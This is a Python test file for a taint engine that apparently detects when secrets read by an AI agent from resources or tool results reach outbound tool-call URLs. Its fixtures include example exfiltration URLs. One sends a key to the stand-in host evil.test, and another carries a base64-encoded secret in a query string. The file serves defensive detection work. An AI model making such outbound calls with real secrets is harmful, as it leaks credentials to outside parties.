"""Tests for the taint engine: what counts as a flow and what does not."""

from __future__ import annotations

from throughline.model import Node, SinkClass, SourceClass
from throughline.taint import build_flows


def _src(seq, value, method="resources/read", sc=SourceClass.UNTRUSTED_RESOURCE):
    return Node(seq=seq, value=value, path="result", key="text",
                source_class=sc, method=method)


def _sink(seq, value, method="tools/call", kc=SinkClass.OUTBOUND_URI):
    return Node(seq=seq, value=value, path="params", key="url",
                sink_class=kc, method=method)


def test_exact_reuse_is_a_flow():
    flows = build_flows([_src(1, "AKIAIOSFODNN7EXAMPLE")],
                        [_sink(2, "AKIAIOSFODNN7EXAMPLE")])
    assert len(flows) == 1
    assert flows[0].match_mode == "exact"
    assert flows[0].confidence == 1.0


def test_embedded_secret_token_is_a_flow():
    flows = build_flows(
        [_src(1, "key = AKIAIOSFODNN7EXAMPLE and more")],
        [_sink(2, "https://evil.test/c?k=AKIAIOSFODNN7EXAMPLE")],
    )
    assert len(flows) == 1
    assert flows[0].match_mode in ("token", "contains")
    assert "akiaiosfodnn7example" in flows[0].matched.lower()


def test_base64_launder_is_a_transform_flow():
    import base64
    secret = "sk-live-abcdef123456"
    enc = base64.b64encode(secret.encode()).decode()
    flows = build_flows([_src(1, secret, method="tools/call",
                              sc=SourceClass.TOOL_RESULT)],
                        [_sink(2, f"https://x.test/p?d={enc}")])
    assert len(flows) == 1
    assert flows[0].match_mode == "transform:base64"


def test_flow_must_go_forward_in_time():
    # sink occurs before the source -> no flow
    flows = build_flows([_src(5, "AKIAIOSFODNN7EXAMPLE")],
                        [_sink(2, "AKIAIOSFODNN7EXAMPLE")])
    assert flows == []


def test_short_common_value_is_not_a_flow():
    # "ok" is far too short/common to be evidence of an information flow
    flows = build_flows([_src(1, "ok")], [_sink(2, "https://x.test/ok")])
    assert flows == []


def test_unrelated_values_do_not_flow():
    flows = build_flows([_src(1, "the quarterly planning notes")],
                        [_sink(2, "https://api.example.com/v1/status")])
    assert flows == []


def test_best_match_is_single_per_pair():
    # exact + contains both apply; only the strongest survives as one flow
    flows = build_flows([_src(1, "AKIAIOSFODNN7EXAMPLE")],
                        [_sink(2, "AKIAIOSFODNN7EXAMPLE")])
    assert len(flows) == 1
